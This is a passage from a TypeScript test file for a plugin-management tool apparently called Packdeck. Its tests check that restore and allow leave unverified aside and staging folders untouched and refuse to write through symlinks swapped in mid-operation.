    assert.deepEqual(listing(run.plugin), ["keep.txt"], "the folder at the plugin's name was not replaced");
    assert.deepEqual(run.tree(run.previous), run.tree(run.snapshot), "the plugin moved aside is whole");
    assert.ok(run.skipped.some((line) => line.includes("left there whole, since another folder now holds the plugin's name")), run.skipped.join(" | "));
  }
});

// Source: review of restore's publication backup. The plugin's name now holds another folder by the look that accepts
// the aside name, so nothing is moved aside: that folder stays at the name and the plugin moved earlier is not lost.
test("restore moves aside only the folder the look accepting the aside name still sees at the plugin's name", (t) => {
  const run = backupRun(t, "aside", () => {}, false, ({ plugin }) => {
    fs.renameSync(plugin, `${plugin}-moved`);
    fs.mkdirSync(plugin);
    fs.writeFileSync(path.join(plugin, "keep.txt"), "not Packdeck's");
  });
  assert.deepEqual(listing(run.plugin), ["keep.txt"], "the folder now at the plugin's name was not moved or replaced");
  assert.equal(fs.existsSync(run.previous), false, "nothing was moved aside");
  assert.deepEqual(run.tree(`${run.plugin}-moved`), run.tree(run.snapshot), "the plugin moved away by someone else is whole");
  assert.ok(run.skipped.some((line) => line.startsWith("pd-work (a name it is published under or its earlier plugin is moved aside to is held")), run.skipped.join(" | "));
});

// The earlier plugin is moved on rather than removed before another folder is made at the aside name, since a volume may
// give a folder made just after a removal the removed folder's number, which is what Packdeck tells folders apart by.
test("restore removes the plugin it replaced only when the aside folder is still the one moved there", (t) => {
  const run = backupRun(t, "published", ({ previous }) => {
    fs.renameSync(previous, `${previous}-moved`);
    fs.mkdirSync(previous);
    fs.writeFileSync(path.join(previous, "keep.txt"), "not Packdeck's");
  });
  assert.equal(fs.existsSync(path.join(run.plugin, "codex-mcp.json")), false, "the new plugin was published");
  assert.deepEqual(listing(run.previous), ["keep.txt"], "the other folder was not removed");
  assert.deepEqual(run.skipped, []);
  assert.ok(run.left.some((line) => line.includes("pd-work") && line.includes("is no longer the one moved there, so it was not removed")), run.left.join(" | "));
});

// Source: the choice that Restore leaves a folder alone unless it can verify it is the one it moved or made. Each folder
// here is made at the name just after Packdeck's own was deleted, which is when a volume such as Linux ext4 gives it the
// deleted folder's number; on Windows the number differs anyway, so these fail only where numbers are reused.
test("restore does not remove a folder made at the aside name just after the plugin moved there was deleted", (t) => {
  const run = backupRun(t, "published", ({ previous }) => {
    fs.rmSync(previous, { recursive: true, force: true });
    fs.mkdirSync(previous);
    fs.writeFileSync(path.join(previous, "keep.txt"), "not Packdeck's");
  });
  assert.deepEqual(listing(run.previous), ["keep.txt"], "the other folder was not removed");
  assert.ok(run.left.some((line) => line.includes("pd-work") && line.includes("is no longer the one moved there, so it was not removed")), run.left.join(" | "));
});

test("restore does not put back a folder made at the aside name just after the plugin moved there was deleted", (t) => {
  const run = backupRun(t, "aside", ({ previous }) => {
    fs.rmSync(previous, { recursive: true, force: true });
    fs.mkdirSync(previous);
    fs.writeFileSync(path.join(previous, "keep.txt"), "not Packdeck's");
  }, true);
  assert.equal(run.putBacks, 0, "the other folder was not put back");
  assert.deepEqual(listing(run.previous), ["keep.txt"], "the other folder was not removed");
  assert.ok(run.skipped.some((line) => line.includes("the folder there now is not the one moved, so nothing was put back or removed")), run.skipped.join(" | "));
});

test("restore and allow leave a folder already at the aside name alone", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const previous = `${plugin}.previous`;
  fs.mkdirSync(previous);
  fs.writeFileSync(path.join(previous, "keep.txt"), "not Packdeck's");
  engine.allowPart(part.id, part.hash);
  assert.deepEqual(listing(previous), ["keep.txt"], "allow did not remove it");
  assert.ok(fs.existsSync(path.join(plugin, "codex-mcp.json")), "allow wrote the plugin");
  const lines = engine.restore();
  assert.deepEqual(listing(previous), ["keep.txt"], "restore did not take or remove it");
  assert.ok(fs.existsSync(path.join(plugin, "codex-mcp.json")), "the plugin restore could not swap stays as it was");
  assert.ok(lines.some((line) => line.includes("pd-work (a name it is published under or its earlier plugin is moved aside to is held")), lines.join(String.fromCharCode(10)));
});

test("restore names a plugin left only under the aside name, without putting it back or removing it", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const previous = `${plugin}.previous`;
  fs.renameSync(plugin, previous);
  const before = fs.readdirSync(previous, { recursive: true }).sort();
  const lines = engine.restore();
  assert.equal(fs.existsSync(plugin), false, "it was not put back");
  assert.deepEqual(fs.readdirSync(previous, { recursive: true }).sort(), before, "it was not changed or removed");
  assert.ok(lines.some((line) => line.includes("pd-work is not in its place, and something is at pd-work.previous")), lines.join(String.fromCharCode(10)));
  // The audit names the folder as kept, never as an agent's copy anyone is told to remove.
  assert.ok(lines.includes(`${previous} is the name a write moves the generated plugin it replaces aside to; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`), lines.join(String.fromCharCode(10)));
  assert.deepEqual(lines.filter((line) => line.includes(previous) && line.includes("remove")), []);
});

// Source: README, Parts and Restore: whatever is at a generated plugin's aside or staging name is named as kept and
// unchecked, never read as a copy agents load nor counted as one to remove, while an agent's own copy under a name of
// that form is still read.
test("aside names in the generated plugins are kept rows in Deny and Parts, never copies to remove", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const previous = `${plugin}.previous`;
  const staging = `${plugin}.next`;
  // The aside name holds a plain copy of the plugin with the tool server, so reading it would find that server active.
  fs.cpSync(plugin, previous, { recursive: true });
  // Codex's cache holds a copy of the same plugin under a folder of the aside name's form.
  const cached = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work.previous", "1.0.0");
  fs.cpSync(plugin, cached, { recursive: true });
  const effects = (engine.denyPart(part.id) as { effects: string[] }).effects;
  // Deny's write replaces any staging folder, so the staging name is made a link after it.
  const elsewhere = path.join(path.dirname(homes.packdeck), "staging-elsewhere");
  fs.cpSync(plugin, elsewhere, { recursive: true });
  fs.symlinkSync(elsewhere, staging, "junction");
  const asideId = "the name a write moves the generated plugin it replaces aside to";
  const stagingId = "the name a write builds a generated plugin under before putting it in place";
  const kept = (where: string, id: string) => `${where} is ${id}; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`;
  // Every place Parts lists or opens is recorded, to show the aside and staging names are never read as copies.
  const touched: string[] = [];
  for (const name of ["opendirSync", "readdirSync", "openSync", "readFileSync"] as const) {
    const original = fs[name] as (...args: unknown[]) => unknown;
    t.mock.method(fs, name, (...args: unknown[]) => (typeof args[0] === "number" || touched.push(path.resolve(String(args[0]))), original(...args)));
  }
  const under = (place: string, folder: string) => place === folder || place.startsWith(folder + path.sep);
  const views = [engine.parts(), engine.parts("Work")];
  assert.deepEqual(touched.filter((place) => [previous, staging, elsewhere].some((folder) => under(place, folder))), []);
  assert.ok(touched.some((place) => under(place, cached)), touched.join(String.fromCharCode(10)));
  assert.ok(effects.includes(kept(previous, asideId)), effects.join(String.fromCharCode(10)));
  assert.deepEqual(effects.filter((line) => line.includes(previous) && line !== kept(previous, asideId)), []);
  assert.ok(effects.some((line) => line.includes(cached) && line.includes("remove that copy")), effects.join(String.fromCharCode(10)));
  for (const rows of views) {
    const listed = rows as { id: string; kind: string; status?: string; activeIn?: string[]; keptIn?: string[] }[];
    assert.deepEqual(listed.filter((row) => row.kind === "kept").map(({ id, status, keptIn }) => ({ id, status, keptIn })).sort((a, b) => a.keptIn![0].localeCompare(b.keptIn![0])), [
      { id: stagingId, status: "kept", keptIn: [staging] },
      { id: asideId, status: "kept", keptIn: [previous] },
    ].sort((a, b) => a.keptIn[0].localeCompare(b.keptIn[0])));
    const activeIn = listed.flatMap((row) => (row.status === "still-active" ? row.activeIn ?? [] : []));
    assert.deepEqual(activeIn.filter((where) => where.startsWith(previous) || where.startsWith(staging) || where.startsWith(elsewhere)), []);
    assert.ok(activeIn.some((where) => where.startsWith(cached)), activeIn.join(String.fromCharCode(10)));
  }
});

// The two ways a look at the writer's lowercase spelling leaves it uncompared with an entry spelled otherwise: the look
// fails, or the volume gives no file identity (an inode of 0) to compare, so the entry's own look stands in for it.
const UNCOMPARED = {
  "the look fails": (_spelled: string, _lstat: typeof fs.lstatSync) => (written: string) => {
    throw Object.assign(new Error(`EACCES: permission denied, lstat '${written}'`), { code: "EACCES" });
  },
  "the look gives no file identity": (spelled: string, lstat: typeof fs.lstatSync) => (_written: string) => {
    const own = lstat(spelled, { bigint: true });
    return Object.assign(Object.create(Object.getPrototypeOf(own)), own, { ino: 0n });
  },
} as const;
const leaveUncompared = (t: TestContext, how: keyof typeof UNCOMPARED, spelled: string) => {
  const written = path.join(path.dirname(spelled), path.basename(spelled).toLowerCase());
  const lstat = fs.lstatSync;
  const answer = UNCOMPARED[how](spelled, lstat);
  t.mock.method(fs, "lstatSync", (file: fs.PathLike, ...rest: []) => (path.resolve(String(file)) === written ? answer(written) : lstat(file, ...rest)));
};

// Source: README, Parts and Restore: a name Packdeck cannot compare with the aside name it writes is named as kept and
// unchecked, never audited as a copy or given removal advice.
for (const how of Object.keys(UNCOMPARED) as (keyof typeof UNCOMPARED)[]) test(`an aside-form name Packdeck cannot compare with its own spelling is kept as unchecked when ${how}`, (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const spelled = path.join(plugins, "PD-Work.Previous");
  fs.cpSync(path.join(plugins, "pd-work"), spelled, { recursive: true });
  engine.denyPart(part.id);
  leaveUncompared(t, how, spelled);
  const id = "the name a write moves the generated plugin it replaces aside to";
  const lines = activeCopies(homes.packdeck, homes, loadApprovals(homes.packdeck)).filter((item) => item.where.toLowerCase().startsWith(spelled.toLowerCase())).map(activeLine);
  assert.deepEqual(lines, [`${spelled} may be ${id}, which Packdeck could not check; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`]);
  for (const rows of [engine.parts(), engine.parts("Work")]) {
    const listed = rows as { id: string; kind: string; status?: string; activeIn?: string[]; keptIn?: string[]; unchecked?: boolean }[];
    assert.deepEqual(listed.filter((row) => row.kind === "kept"), [{ id, kind: "kept", status: "kept", keptIn: [spelled], unchecked: true }]);
    assert.deepEqual(listed.flatMap((row) => (row.status === "still-active" ? row.activeIn ?? [] : [])).filter((where) => where.toLowerCase().startsWith(spelled.toLowerCase())), []);
  }
});

// Source: README, Allow: a kept aside or staging name is no agent copy, so it holds no yes back after a failed Allow even
// when the two audits made after the failure, one with the new yes and one without it, see it differently.
test("a kept name observed differently by the two audits of a failed Allow holds no yes back", (t) => {
  let failing = false;
  const { homes, engine, notes } = withRunner(t, (_homes, agent) => {
    if (agent === "claude" && failing) {
      failing = false;
      throw new Error("an agent command is still running");
    }
  });
  const part = notes();
  // A name of the aside form for a plugin Packdeck does not write now, so no write in this test reaches it.
  const spelled = path.join(homes.packdeck, "generated", "marketplace", "plugins", "PD-Other.Previous");
  fs.mkdirSync(spelled, { recursive: true });
  // Each look at the lowercase spelling alternates between failing and the volume's own answer, so two audits in a row
  // never see the name the same way: unchecked in one, and in the other kept as compared or not one of these names.
  const written = path.join(path.dirname(spelled), "pd-other.previous");
  const lstat = fs.lstatSync;
  let looks = 0;
  t.mock.method(fs, "lstatSync", (file: fs.PathLike, ...rest: []) => {
    if (path.resolve(String(file)) !== written || looks++ % 2 === 1) return lstat(file, ...rest);
    throw Object.assign(new Error(`EACCES: permission denied, lstat '${written}'`), { code: "EACCES" });
  });
  failing = true;
  assert.throws(() => engine.allowPart(part.id, part.hash), (error: Error) => {
    assert.match(error.message, /an agent command is still running/);
    assert.ok(!error.message.includes("the yes stays recorded"), error.message);
    return true;
  });
  assert.ok(looks >= 2, `the lowercase spelling was looked at ${looks} times`);
  assert.equal(notes().status, "needs-yes");
});

// Source: README, Allow and Restore: a kept name whose spelling could not be compared is no copy Packdeck could not read,
// so it holds no yes back after a failed Allow and Restore names it as kept, not as a copy it could not check.
test("an uncompared aside-form name neither holds a failed yes back nor reads as an unchecked copy on Restore", (t) => {
  let failing = false;
  const { homes, engine, notes } = withRunner(t, (_homes, agent) => {
    if (agent === "claude" && failing) {
      failing = false;
      throw new Error("an agent command is still running");
    }
  });
  const part = notes();
  // A name of the aside form for a plugin Packdeck does not write now, so no write in this test reaches it.
  const spelled = path.join(homes.packdeck, "generated", "marketplace", "plugins", "PD-Other.Previous");
  fs.mkdirSync(spelled, { recursive: true });
  leaveUncompared(t, "the look fails", spelled);
  const line = `${spelled} may be the name a write moves the generated plugin it replaces aside to, which Packdeck could not check; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`;
  failing = true;
  assert.throws(() => engine.allowPart(part.id, part.hash), (error: Error) => {
    assert.match(error.message, /an agent command is still running/);
    assert.ok(!error.message.includes("the yes stays recorded"), error.message);
    return true;
  });
  assert.equal(notes().status, "needs-yes");
  const effects = engine.restore();
  assert.ok(effects.includes(line), effects.join(String.fromCharCode(10)));
  assert.deepEqual(effects.filter((item) => item.includes(spelled) && item !== line), []);
});

// Source: README, Parts: an aside name is kept in any spelling the volume treats as that name.
test("an aside name spelled in other letter case is kept where the volume treats it as the same name", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const spelled = path.join(plugins, "PD-Work.Previous");
  fs.cpSync(path.join(plugins, "pd-work"), spelled, { recursive: true });
  if (!fs.existsSync(path.join(plugins, "pd-work.previous"))) {
    t.skip("this volume tells letter case apart, so the writer never reaches that spelling");
    return;
  }
  const effects = (engine.denyPart(part.id) as { effects: string[] }).effects;
  const line = `${spelled} is the name a write moves the generated plugin it replaces aside to; Packdeck kept what is there as it is and did not check it, so it may still hold hooks or tool servers`;
  assert.deepEqual(effects.filter((item) => item.toLowerCase().includes(spelled.toLowerCase())), [line]);
  for (const rows of [engine.parts(), engine.parts("Work")]) {
    const listed = rows as { kind: string; status?: string; activeIn?: string[]; keptIn?: string[] }[];
    assert.deepEqual(listed.filter((row) => row.kind === "kept").map((row) => row.keptIn), [[spelled]]);
    assert.deepEqual(listed.flatMap((row) => (row.status === "still-active" ? row.activeIn ?? [] : [])).filter((where) => where.toLowerCase().startsWith(spelled.toLowerCase())), []);
  }
});

// Source: README, Restore: the notice for a plugin missing from its place reads the aside name's own look: one that finds it gone says nothing, and one that never reached it says it could not check it.
test("restore's stranded aside notice follows the aside name's own look", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const plugin = path.join(plugins, "pd-work");
  const absent = (slug: string) => !slug.endsWith(".previous");
  const sight = (where: string): fs.BigIntStats | "absent" => {
    try {
      return fs.lstatSync(where, { bigint: true });
    } catch {
      return "absent";
    }
  };
  type Seen = { looks: (fs.BigIntStats | "absent")[]; places?: Map<string, (fs.BigIntStats | "absent")[]> };
  // The plugin and its aside name are both gone by the aside's own look.
  fs.rmSync(plugin, { recursive: true, force: true });
  {
    const skipped: string[] = [];
    const left: string[] = [];
    const allows = (_slug: string, place?: string, seen?: Seen) => {
      if (place !== undefined) seen?.places?.set(path.resolve(place), [sight(place)]);
      return null;
    };
    writeProfilePlugins(homes.packdeck, [], new Map(), new Map(), { allows, absent, skipped, left } as Parameters<typeof writeProfilePlugins>[4]);
    assert.deepEqual([...skipped, ...left], []);
  }
  // Something is at the aside name, but the check refuses before it reaches that name.
  fs.mkdirSync(`${plugin}.previous`);
  {
    const skipped: string[] = [];
    const left: string[] = [];
    const allows = () => "link" as const;
    writeProfilePlugins(homes.packdeck, [], new Map(), new Map(), { allows, absent, skipped, left } as Parameters<typeof writeProfilePlugins>[4]);
    assert.deepEqual(left, ["Packdeck's generated plugin pd-work is not in its place, and Packdeck could not check pd-work.previous (reached through a link or its route could not be checked), where a write that did not finish leaves the plugin it was replacing; Packdeck neither put it back nor removed it, and it may hold hooks or tool servers"]);
  }
});

// Source: review of restore's publication backup. A name Packdeck could not check is said to be unchecked, not seen.
test("restore says it could not check the aside name when that name is a link", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const previous = `${plugin}.previous`;
  fs.renameSync(plugin, path.join(path.dirname(homes.packdeck), "pd-work-elsewhere"));
  fs.symlinkSync(path.join(path.dirname(homes.packdeck), "pd-work-elsewhere"), previous, "junction");
  const lines = engine.restore();
  assert.equal(fs.existsSync(plugin), false, "nothing was put back");
  assert.ok(lines.some((line) => line.includes("pd-work is not in its place, and Packdeck could not check pd-work.previous (")), lines.join(String.fromCharCode(10)));
  assert.equal(lines.some((line) => line.includes("something is at pd-work.previous")), false);
});

// Source: review of restore's publication backup. A failure after the generated plugins are rewritten, here an unreadable
// quarantine journal, keeps restore's notices beside its own error for the CLI and the desktop.
test("restore keeps its notices beside a failure after the plugins are rewritten", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  fs.renameSync(plugin, `${plugin}.previous`);
  fs.mkdirSync(path.join(homes.packdeck, "disabled"), { recursive: true });
  fs.writeFileSync(path.join(homes.packdeck, "disabled", "manifest.json"), "{ not json");
  assert.throws(() => engine.restore(), (error: Error) => error instanceof SyntaxError && error.message.includes("pd-work is not in its place, and something is at pd-work.previous"));
});

test("restore reports a replaced plugin it left aside, after it finishes and when a later step fails", (t) => {
  for (const failing of [false, true]) {
    const { homes, engine, notes } = withRunner(t, () => {});
    const part = notes();
    engine.allowPart(part.id, part.hash);
    const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
    const previous = `${plugin}.previous`;
    const rename = fs.renameSync;
    const mock = t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
      if (failing && String(to).endsWith("state.json")) throw new Error("the state file could not be saved");
      rename(from, to);
      if (path.resolve(String(to)) === plugin && path.resolve(String(from)) === `${plugin}.next`) {
        // Moved on rather than removed, for the same reason as in the test above.
        rename(previous, `${previous}-moved`);
        fs.mkdirSync(previous);
      }
    });
    const said = "Packdeck's generated plugin pd-work: the folder at pd-work.previous, where its earlier plugin was moved aside, is no longer the one moved there";
    if (failing) assert.throws(() => engine.restore(), (error: Error) => error.message.includes("the state file could not be saved") && error.message.includes(said));
    else assert.ok(engine.restore().some((line) => line.includes(said)));
    assert.ok(fs.existsSync(previous), "the other folder was not removed");
    mock.mock.restore();
  }
});

// A link that appears at the staging folder after the first file is written takes the rest of the writes: none of them
// follows it, the folder behind it is left empty, and the plugin is named as skipped.
test("restore writes nothing through a staging folder that becomes a link while it is being written", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const staging = path.join(plugins, "pd-work.next");
  const behind = path.join(path.dirname(homes.packdeck), "behind-staging");
  fs.mkdirSync(behind, { recursive: true });
  let swapped = false;
  const chmod = fs.chmodSync;
  t.mock.method(fs, "chmodSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const answer = (chmod as (...args: unknown[]) => unknown)(file, ...rest);
    if (!swapped) {
      swapped = true;
      fs.renameSync(staging, `${staging}-moved`);
      fs.symlinkSync(behind, staging, "junction");
    }
    return answer;
  });
  const lines = engine.restore();
  assert.ok(swapped);
  assert.deepEqual(fs.readdirSync(behind), [], "nothing was written behind the link");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("did not rewrite them")), lines.join(String.fromCharCode(10)));
});

// A folder inside staging that becomes a link takes the writes into it: none follows it, what is behind it stays, and the
// plugin is named as skipped.
test("restore writes nothing through a folder inside staging that becomes a link", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
  const behind = path.join(path.dirname(homes.packdeck), "behind-skills");
  fs.mkdirSync(behind, { recursive: true });
  fs.writeFileSync(path.join(behind, "keep.txt"), "kept\n");
  let swapped = false;
  const write = fs.writeFileSync;
  t.mock.method(fs, "writeFileSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const answer = (write as (...args: unknown[]) => unknown)(file, ...rest);
    if (!swapped && String(file).startsWith(path.join(staging, "skills") + path.sep)) {
      swapped = true;
      // The notes pack has a command written after its skill: its folder is made a link before the writer reaches it.
      fs.symlinkSync(behind, path.join(staging, "commands"), "junction");
    }
    return answer;
  });
  const lines = engine.restore();
  assert.ok(swapped);
  assert.deepEqual(fs.readdirSync(behind), ["keep.txt"], "nothing was written or removed behind the nested link");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("did not rewrite them")), lines.join(String.fromCharCode(10)));
});

// A skill's companion file is copied after its source is opened: a folder above its output that becomes a link by then
// takes no write, since the output's route is checked once more right before it is opened.
test("restore writes no companion file through a folder that becomes a link while its source is opened", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const kit = path.join(root, "kit");
  fs.cpSync(toolkit, kit, { recursive: true });
  fs.writeFileSync(path.join(kit, "skills", "review-pr", "checklist.md"), "- tests pass\n");
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner: { run: () => success } });
  const pack = engine.add(kit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
  const behind = path.join(root, "behind-review");
  fs.mkdirSync(behind, { recursive: true });
  fs.writeFileSync(path.join(behind, "keep.txt"), "kept\n");
  let swapped = false;
  const open = fs.openSync;
  t.mock.method(fs, "openSync", (file: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const answer = (open as (...args: unknown[]) => number)(file, flags, ...rest);
    if (!swapped && !String(file).startsWith(staging) && String(file).endsWith("checklist.md")) {
      swapped = true;
      fs.renameSync(path.join(staging, "skills", "review-pr"), path.join(staging, "skills", "review-pr-moved"));
      fs.symlinkSync(behind, path.join(staging, "skills", "review-pr"), "junction");
    }
    return answer;
  });
  const lines = engine.restore();
  assert.ok(swapped);
  assert.deepEqual(fs.readdirSync(behind), ["keep.txt"], "no companion file was written behind the link");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("did not rewrite them")), lines.join(String.fromCharCode(10)));
});

// The version hash lists and reads staging after the files are written. A folder in it that becomes a link before the
// listing, or before a file is opened, is refused: the plugin is not hashed, not published, and is named as not rewritten.
for (const moment of ["listing", "opening a file"] as const) {
  test(`restore does not hash and publish a staging folder that becomes a link before ${moment}`, (t) => {
    const { homes, engine, notes } = withRunner(t, () => {});
    const part = notes();
    engine.allowPart(part.id, part.hash);
    const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
    const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
    const behind = path.join(path.dirname(homes.packdeck), "behind-skills");
    fs.mkdirSync(behind, { recursive: true });
    for (const skill of fs.readdirSync(path.join(plugin, "skills"))) {
      fs.mkdirSync(path.join(behind, skill), { recursive: true });
      fs.writeFileSync(path.join(behind, skill, "SKILL.md"), "other\n");
    }
    const before = fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8");
    let swapped = false;
    const swap = () => {
      swapped = true;
      fs.renameSync(path.join(staging, "skills"), path.join(staging, "skills-moved"));
      fs.symlinkSync(behind, path.join(staging, "skills"), "junction");
    };
    const inHash = (file: unknown) => !swapped && typeof file === "string" && file.includes("pd-work.next") && !file.includes("skills-moved") && new Error().stack?.includes("contentHash");
    const list = fs.opendirSync;
    const open = fs.openSync;
    if (moment === "listing") {
      t.mock.method(fs, "opendirSync", (file: fs.PathLike, ...rest: unknown[]) => {
        if (inHash(file) && String(file) === staging) swap();
        return (list as (...args: unknown[]) => unknown)(file, ...rest);
      });
    } else {
      t.mock.method(fs, "openSync", (file: fs.PathLike, ...rest: unknown[]) => {
        if (inHash(file) && String(file).includes(`${path.sep}skills${path.sep}`)) swap();
        return (open as (...args: unknown[]) => unknown)(file, ...rest);
      });
    }
    const lines = engine.restore();
    assert.ok(swapped);
    assert.equal(fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8"), before, "the plugin was not republished");
    assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("did not rewrite them")), lines.join(String.fromCharCode(10)));
  });
}

// A version read that fails on a listing or a file is an unverified output of that one plugin: it is named, the published
// plugin stays as it was, and restore itself finishes instead of throwing out of the rewrite loop.
test("restore names a plugin whose version could not be read and still finishes", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const before = fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8");
  const list = fs.opendirSync;
  let failed = false;
  t.mock.method(fs, "opendirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (!failed && String(file).includes("pd-work.next") && new Error().stack?.includes("contentHash")) {
      failed = true;
      throw Object.assign(new Error("denied"), { code: "EACCES" });
    }
    return (list as (...args: unknown[]) => unknown)(file, ...rest);
  });
  const lines = engine.restore();
  assert.ok(failed);
  assert.equal(fs.readFileSync(path.join(plugin, ".codex-plugin", "plugin.json"), "utf8"), before, "the plugin was not republished");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging output could not be listed and read as checked files")), lines.join(String.fromCharCode(10)));
});

// One plugin's refused version read, and a staging cleanup that fails after it, skip that plugin alone: the sibling plugin
// holds the allowed tool server until restore, and loses it there, while the skip names the cleanup failure beside its cause.
test("restore still takes the tool server out of a sibling plugin after one plugin's version read is refused and its cleanup fails", (t) => {
  const { homes, engine, notes, pack } = withRunner(t, () => {});
  engine.createProfile("Home");
  engine.addToProfile("Home", pack.id);
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const sibling = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-home");
  assert.ok(fs.existsSync(path.join(sibling, "codex-mcp.json")), "the sibling holds the allowed server before restore");
  const list = fs.opendirSync;
  const remove = fs.rmdirSync;
  let failed = false;
  t.mock.method(fs, "opendirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (!failed && String(file).includes("pd-work.next") && new Error().stack?.includes("contentHash")) {
      failed = true;
      throw Object.assign(new Error("denied"), { code: "EACCES" });
    }
    return (list as (...args: unknown[]) => unknown)(file, ...rest);
  });
  t.mock.method(fs, "rmdirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (failed && String(file).endsWith("pd-work.next")) throw Object.assign(new Error("busy"), { code: "EBUSY" });
    return (remove as (...args: unknown[]) => unknown)(file, ...rest);
  });
  const lines = engine.restore();
  assert.ok(failed);
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging output could not be listed and read as checked files") && line.includes("its staging folder could not be cleaned: busy")), lines.join(String.fromCharCode(10)));
  assert.ok(!lines.some((line) => line.includes("pd-home") && line.includes("did not rewrite")), lines.join(String.fromCharCode(10)));
  assert.ok(!fs.existsSync(path.join(sibling, "codex-mcp.json")), "restore took the server out of the later plugin");
});

// A staged file that differs from what the writer wrote is not published, whether it changed before the version was read
// (two reads of it would agree) or after, while the last manifest is written: the staged tree is checked against the
// writer's own record, and the earlier plugin stays. The changed file no longer holds what the writer wrote, so the
// cleanup leaves it, with the staging folder, and removes the rest.
for (const [when, after] of [["before the version was read", path.join("pd-work.next", "plugin.json")], ["after the version was read", path.join("pd-work.next", ".codex-plugin", "plugin.json")]] as const) {
  test(`restore does not publish a plugin whose staged file changed ${when}`, (t) => {
    const { engine, notes, plugin } = withRunner(t, () => {});
    const part = notes();
    engine.allowPart(part.id, part.hash);
    const before = fs.readFileSync(path.join(plugin, "plugin.json"), "utf8");
    const write = fs.writeFileSync;
    t.mock.method(fs, "writeFileSync", (file: fs.PathOrFileDescriptor, ...rest: unknown[]) => {
      const result = (write as (...args: unknown[]) => unknown)(file, ...rest);
      if (String(file).endsWith(after)) {
        // The same length as what was written, so only its digest tells it apart.
        const target = path.join(String(file).slice(0, String(file).indexOf("pd-work.next") + "pd-work.next".length), "plugin.json");
        write(target, "x".repeat(fs.statSync(target).size));
      }
      return result;
    });
    const lines = engine.restore();
    // The plugin agents load comes first: it is what a missed check would have replaced.
    assert.equal(fs.readFileSync(path.join(plugin, "plugin.json"), "utf8"), before, "the plugin agents load was not replaced");
    assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging output could not be listed and read as checked files") && line.includes("its staging folder was left as it is with what is in it")), lines.join(String.fromCharCode(10)));
    assert.deepEqual(fs.readdirSync(`${plugin}.next`, { recursive: true }), ["plugin.json"], "only the changed file was left");
  });
}

// A setup failure, such as the staging folder's skills folder not being made, is reported with the staging it leaves:
// a folder this call never confirmed as its own is left as it is, and the note says so beside the error.
test("a staging folder that already holds the name is left, refused for its profile, and its sibling is still cleaned", (t) => {
  const { homes, engine, notes, pack } = withRunner(t, () => {});
  engine.createProfile("Home");
  engine.addToProfile("Home", pack.id);
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
